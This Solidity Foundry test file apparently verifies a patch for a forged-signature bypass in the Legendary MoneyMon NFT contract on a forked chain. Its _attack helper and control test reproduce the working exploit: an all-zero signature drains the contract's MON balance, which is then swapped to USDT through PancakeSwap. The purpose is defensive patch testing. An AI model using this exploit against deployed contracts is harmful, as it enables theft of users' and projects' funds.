// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Legendary MoneyMon NFT (May 2026) signature bypass.
//
// The fix (patch/fix.diff): recoverSigner() requires the address returned by ecrecover to be
// non-zero. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/LegendaryMoneyMonNft.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-05-LegendaryMoneyMonNft_exp --match-path test/LegendaryMoneyMonNft_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ILegendaryMoneyMonNftPatch {
    function admin() external view returns (address);
    function owner() external view returns (address);
    function changeadmin(address _admin) external;
    function cliamRewred(
        address _paymentaddress,
        uint256 _amount,
        uint256 _nftid,
        uint256 _time,
        string memory _exname,
        bytes memory signature
    ) external;
}

interface IPancakeSmartRouterPatch {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

contract LegendaryMoneyMonNftPatchTest is Test {
    ILegendaryMoneyMonNftPatch constant NFT = ILegendaryMoneyMonNftPatch(0x92D60629FF5d53a0098B51E9b1D59546D1D8e5B6);
    IERC20Min constant MON = IERC20Min(0xA1C1A7341a1713F174D59926E49E4A1228924100);
    IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
    IPancakeSmartRouterPatch constant ROUTER = IPancakeSmartRouterPatch(0x13f4EA83D0bd40E75C8222255bc855a974568Dd4);
    address constant ATTACKER = 0xE1582248C593Df4B367e131922438Fec9D76E787;
    uint256 constant ATTACK_BLOCK = 100_937_039;
    string constant PATCHED_RUNTIME = "patch/runtime/0x92d60629ff5d53a0098b51e9b1d59546d1d8e5b6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", ATTACK_BLOCK - 1);
        vm.label(address(NFT), "LegendaryMoneyMonNft");
        vm.label(address(MON), "MON");
        vm.label(address(USDT), "USDT");
        vm.label(ATTACKER, "Attacker");
    }

    function _applyPatch() internal {
        vm.etch(address(NFT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _forgedSig() internal pure returns (bytes memory) {
        return abi.encodePacked(bytes32(0), bytes32(0), uint8(27)); // r = 0, s = 0, v = 27
    }

    /// The attack from test/LegendaryMoneyMonNft_exp.sol: drain the full MON balance with the
    /// forged signature, then swap it to USDT. Returns the USDT received.
    function _attack(uint256 amount) internal returns (uint256 usdtOut) {
        vm.startPrank(ATTACKER);
        NFT.cliamRewred(address(MON), amount, 0, block.timestamp, "", _forgedSig());
        uint256 stolen = MON.balanceOf(ATTACKER);
        MON.approve(address(ROUTER), stolen);
        usdtOut = ROUTER.exactInputSingle(
            IPancakeSmartRouterPatch.ExactInputSingleParams({
                tokenIn: address(MON),
                tokenOut: address(USDT),
                fee: 2500,
                recipient: ATTACKER,
                amountIn: stolen,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        vm.stopPrank();
    }

    /// Control: the unpatched contract pays out its whole MON balance for a forged signature.
    function test_vulnerable_forgedSignatureDrainsMon() public {
        assertEq(NFT.admin(), address(0), "admin is zero at the fork block");
        uint256 monBefore = MON.balanceOf(address(NFT));
        uint256 usdtBefore = USDT.balanceOf(ATTACKER);

        uint256 usdtOut = _attack(monBefore);

        emit log_named_decimal_uint("vulnerable: MON drained from NFT", monBefore - MON.balanceOf(address(NFT)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT gained", USDT.balanceOf(ATTACKER) - usdtBefore, 18);
        assertEq(MON.balanceOf(address(NFT)), 0, "NFT contract drained");
        assertGt(usdtOut, 85_000 ether, "attacker swapped the MON for > 85k USDT");
    }

    /// The patched contract: the same forged-signature claim reverts; nothing leaves the contract.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(NFT.admin(), address(0), "admin is still zero: the patch does not rely on it");
        uint256 monBefore = MON.balanceOf(address(NFT));
        uint256 usdtBefore = USDT.balanceOf(ATTACKER);
        uint256 attackerMonBefore = MON.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("invalid signature"));
        NFT.cliamRewred(address(MON), monBefore, 0, block.timestamp, "", _forgedSig());

        emit log_named_decimal_uint("patched: MON still held by NFT", MON.balanceOf(address(NFT)), 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(ATTACKER), 18);
        assertEq(MON.balanceOf(address(NFT)), monBefore, "NFT keeps its MON");
        assertEq(MON.balanceOf(ATTACKER), attackerMonBefore, "attacker got no MON");
        assertEq(USDT.balanceOf(ATTACKER), usdtBefore, "attacker got no USDT");
    }

    /// The patch keeps the voucher flow working: a real admin signature still pays out once,
    /// a replay and a non-admin signature are rejected.
    function test_patched_adminSignedClaimStillWorks() public {
        _applyPatch();
        (address signer, uint256 signerKey) = makeAddrAndKey("admin");
        vm.prank(NFT.owner());
        NFT.changeadmin(signer);

        address user = makeAddr("user");
        uint256 amount = 100 ether;
        uint256 time = block.timestamp;
        bytes32 messageHash = keccak256(abi.encodePacked(address(MON), user, uint256(7), amount, time, "reward"));
        bytes32 ethHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", messageHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, ethHash);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 nftBefore = MON.balanceOf(address(NFT));
        vm.prank(user);
        NFT.cliamRewred(address(MON), amount, 7, time, "reward", sig);
        assertEq(MON.balanceOf(user), amount, "user received the signed amount");
        assertEq(MON.balanceOf(address(NFT)), nftBefore - amount, "contract paid exactly the voucher");

        vm.prank(user);
        vm.expectRevert(bytes("signature is use "));
        NFT.cliamRewred(address(MON), amount, 7, time, "reward", sig);

        (, uint256 otherKey) = makeAddrAndKey("not-admin");
        (v, r, s) = vm.sign(otherKey, ethHash);
        vm.prank(user);
        vm.expectRevert(bytes("Envalid_User"));
        NFT.cliamRewred(address(MON), amount, 7, time, "reward", abi.encodePacked(r, s, v));

        vm.prank(user);
        vm.expectRevert(bytes("invalid signature"));
        NFT.cliamRewred(address(MON), amount, 7, time, "reward", _forgedSig());
    }
}
